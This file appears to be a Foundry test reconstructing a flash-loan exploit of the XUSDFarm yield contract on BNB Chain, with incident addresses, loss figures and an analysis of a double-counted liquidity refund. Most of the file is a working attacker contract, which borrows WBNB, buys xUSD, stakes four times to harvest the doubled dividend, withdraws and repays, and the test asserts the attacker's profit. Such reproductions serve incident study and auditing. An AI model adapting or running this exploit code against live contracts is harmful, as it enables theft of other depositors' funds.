// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// @KeyInfo - Total Lost : ~1051 USD (XUSDFarm depositor dividend pool -2.29587 BNB; attacker profit ~896 USD / 1.95734 BNB)
// Attacker : https://bscscan.com/address/0xb8da67bfd698e62145013167ad49abf96dbb3e9a
// Attack Contract : https://bscscan.com/address/0x8fd234ba6b0d5bc7c906f902b7318fd4669d0488
// Vulnerable Contract : https://bscscan.com/address/0x5b25970d20606ffc9c141ae1551fcd0627f4b9b3 (XUSDFarm, YieldFarm.sol)
// Victim : https://bscscan.com/address/0x5b25970d20606ffc9c141ae1551fcd0627f4b9b3 (XUSDFarm's native BNB, meant as other depositors' dividends)
// Attack Tx : https://bscscan.com/tx/0xcb7b8c536024a59d98a9759ccb9ec86e7625cc34945ed2bef26cd6929ab2d896 (block 142247220, index 18)

// @Analysis
// _pairAndLock calls router.addLiquidityETH{value: bnbAmount}(...). Any BNB the router does not use for the
// LP pair is refunded to the caller, XUSDFarm itself, which lands in XUSDFarm's own receive(): that adds the
// refund to dividendsPerToken (crediting it as a reward for every locked depositor) and also bumps
// _totalRewards. But _pairAndLock *also* compares its own balance before/after and sends the very same
// refund a second time, directly to the depositor, as "excess BNB from the LP pairing". The refund is
// therefore booked twice: once as a dividend owed to the whole pool, and once as an immediate refund to
// whoever just staked. Because the attacker's own stake dominates totalLocked (it is nearly the only staker),
// the dividend half of the double-booking is paid back to the attacker itself on the next deposit, before any
// other depositor can claim a share: _lock() calls _claimReward() first when tokensLocked > 0.
// 1. Flash-loan WBNB from Moolah, buy xUSD with part of it.
// 2. Call stakeInXUSD() four times with the same xUSD/BNB amounts; each call first claims the dividend that
//    the *previous* round's refund created (paid straight back to the attacker in native BNB), then re-stakes.
// 3. emergencyWithdraw() the locked LP (skipping the unclaimed last round's dividend), burn the LP for
//    xUSD + WBNB, sell the leftover xUSD back for BNB, and repay the flash loan.
// Amounts (flash size, buy size, per-round stake size) are the exact values decoded from the on-chain tx's
// calldata; the exploit itself is reconstructed with Moolah/PancakeRouter/XUSDFarm calls, not replayed
// calldata or the attacker's deployed contract.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IXUSDFarm {
    function stakeInXUSD(uint256 amountXUSD) external payable;
    function emergencyWithdraw() external;
}

interface IPancakeRouter {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function removeLiquidityETHSupportingFeeOnTransferTokens(
        address token,
        uint256 liquidity,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountETH);
}

IWETH constant WBNB = IWETH(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant XUSD = IERC20(0x324E8E649A6A3dF817F97CdDBED2b746b62553dD);
IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
IXUSDFarm constant FARM = IXUSDFarm(0x5B25970D20606fFc9c141aE1551FCd0627f4b9B3);
IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IERC20 constant LP = IERC20(0x028aAB9FdDA8ea56CC48014A39006ACA73fA042f);

contract XUSDFarmAttacker {
    address immutable owner = msg.sender;

    uint256 constant FLASH_WBNB = 2_512_000_000_000_000_000_000;
    uint256 constant BUY_BNB = 2_000_000_000_000_000_000_000;
    uint256 constant STAKE_XUSD = 1_227_130_740_009_445_380;
    uint256 constant STAKE_BNB = 64_000_000_000_000_000_000;

    function attack() external {
        MOOLAH.flashLoan(address(WBNB), FLASH_WBNB, "");

        WBNB.transfer(owner, WBNB.balanceOf(address(this)));
        (bool s,) = owner.call{value: address(this).balance}("");
        require(s);
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH));

        WBNB.approve(address(ROUTER), type(uint256).max);
        XUSD.approve(address(FARM), type(uint256).max);
        XUSD.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(MOOLAH), assets);
        WBNB.withdraw(assets);

        address[] memory buyPath = new address[](2);
        (buyPath[0], buyPath[1]) = (address(WBNB), address(XUSD));
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: BUY_BNB}(
            0, buyPath, address(this), block.timestamp
        );

        for (uint256 i = 0; i < 4; i++) {
            FARM.stakeInXUSD{value: STAKE_BNB}(STAKE_XUSD);
        }

        FARM.emergencyWithdraw();

        LP.approve(address(ROUTER), type(uint256).max);
        ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
            address(XUSD), LP.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );

        address[] memory sellPath = new address[](2);
        (sellPath[0], sellPath[1]) = (address(XUSD), address(WBNB));
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            XUSD.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp
        );

        WBNB.deposit{value: address(this).balance}();
    }

    receive() external payable {}
}

contract XUSDFarmExploit is Test {
    uint256 constant ATTACKER_PROFIT_BNB = 1_957_336_423_731_224_911; // on-chain transfer to the attacker EOA

    function setUp() public {
        vm.createSelectFork("bsc", 142_247_219);
        vm.roll(142_247_220);
        vm.warp(1_798_579_442);
    }

    function testExploit() public {
        uint256 before = address(this).balance + WBNB.balanceOf(address(this));

        new XUSDFarmAttacker{salt: keccak256("XUSDFarm")}().attack();

        uint256 profit = (address(this).balance + WBNB.balanceOf(address(this))) - before;
        emit log_named_decimal_uint("attacker profit (native BNB + WBNB)", profit, 18);
        assertApproxEqAbs(profit, ATTACKER_PROFIT_BNB, 1e14, "profit matches the on-chain transfer to the attacker EOA within dust");
    }

    receive() external payable {}
}
